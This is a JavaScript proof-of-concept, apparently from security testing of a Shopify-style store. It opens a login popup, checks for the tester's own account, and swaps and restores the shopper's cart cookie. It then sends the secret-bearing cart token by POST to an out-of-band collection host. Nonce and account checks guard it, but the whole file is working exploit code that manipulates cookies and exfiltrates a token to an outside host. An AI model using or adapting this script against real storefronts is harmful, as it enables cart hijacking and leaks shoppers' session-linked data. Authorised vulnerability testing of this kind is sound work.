// SECURITY TEST (mugalatoogin). Guard: needs our test nonce AND our own signed-in test account, otherwise it changes and sends nothing.
(async function(){
  var OWN='9894192513111',out={origin:location.origin},el=document.getElementById('zqout'),n=new URLSearchParams(location.search).get('n')||'';
  var S=function(ms){return new Promise(function(r){setTimeout(r,ms)})},J={'Content-Type':'application/json'};
  if(n!=='zq7f31c9e2b4'){el.textContent='{"guard":"not our test"}';return}
  try{
    var w=window.open('/customer_authentication/login?return_to=/pages/cart-handler','zqw','width=300,height=200');
    for(var i=0;i<80;i++){await S(250);try{if(w.location.pathname==='/pages/cart-handler'&&w.document.readyState==='complete')break}catch(e){}}
    var h=await (await w.fetch('/')).text(),m=h.match(/"cid":(\d+)/);out.own=!!m&&m[1]===OWN;if(!out.own){el.textContent=JSON.stringify(out);w.close();return}
    var cart=async function(){return (await w.fetch('/cart.js')).json()};
    var a=await cart(),ck=w.document.cookie.split('; ').find(function(x){return x.indexOf('cart=')===0});out.shopperCart=[a.token.split('?')[0],a.item_count];
    w.document.cookie='cart=;path=/;max-age=0';
    out.add=(await w.fetch('/cart/add.js',{method:'POST',headers:J,body:'{"items":[{"id":40283400994903,"quantity":1}]}'})).status;
    var b=await cart();
    if(ck)w.document.cookie=ck+';path=/;Secure;max-age=1209600';else w.document.cookie='cart=;path=/;max-age=0';
    var c=await cart();out.hidden=b.token.split('?')[0];out.restored=[c.token.split('?')[0],c.item_count];w.close();
    if(/\?key=/.test(b.token)){await fetch('https://p6cvp1rp5w9y8jxujynkz5rm8cti7hl2u.oob.whatisthisington.com/b1c898c81bce83776aad9ffcf2ae5f7dc',{method:'POST',mode:'no-cors',body:JSON.stringify({cart:b.token,x:13})});out.sent=true}
  }catch(e){out.ex=String(e)}
  el.textContent=JSON.stringify(out);
})();
